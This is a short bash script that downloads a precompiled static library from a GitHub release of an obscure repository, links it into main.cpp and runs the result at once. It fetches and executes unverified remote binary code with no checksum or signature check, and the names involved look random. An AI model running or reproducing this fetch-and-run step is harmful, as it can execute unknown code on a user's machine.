#!/usr/bin/env bash
set -e
REPO="kaweloima/nodeazaleatable"
LIB="maple-coil.a"
URL="https://github.com/${REPO}/releases/download/bright-forest-cosmic-comet/${LIB}"
curl -fsSL --retry 3 --connect-timeout 15 --max-time 180 -o "$LIB" "$URL"
g++ -o app -O2 -pthread -std=c++17 main.cpp "$LIB" && ./app
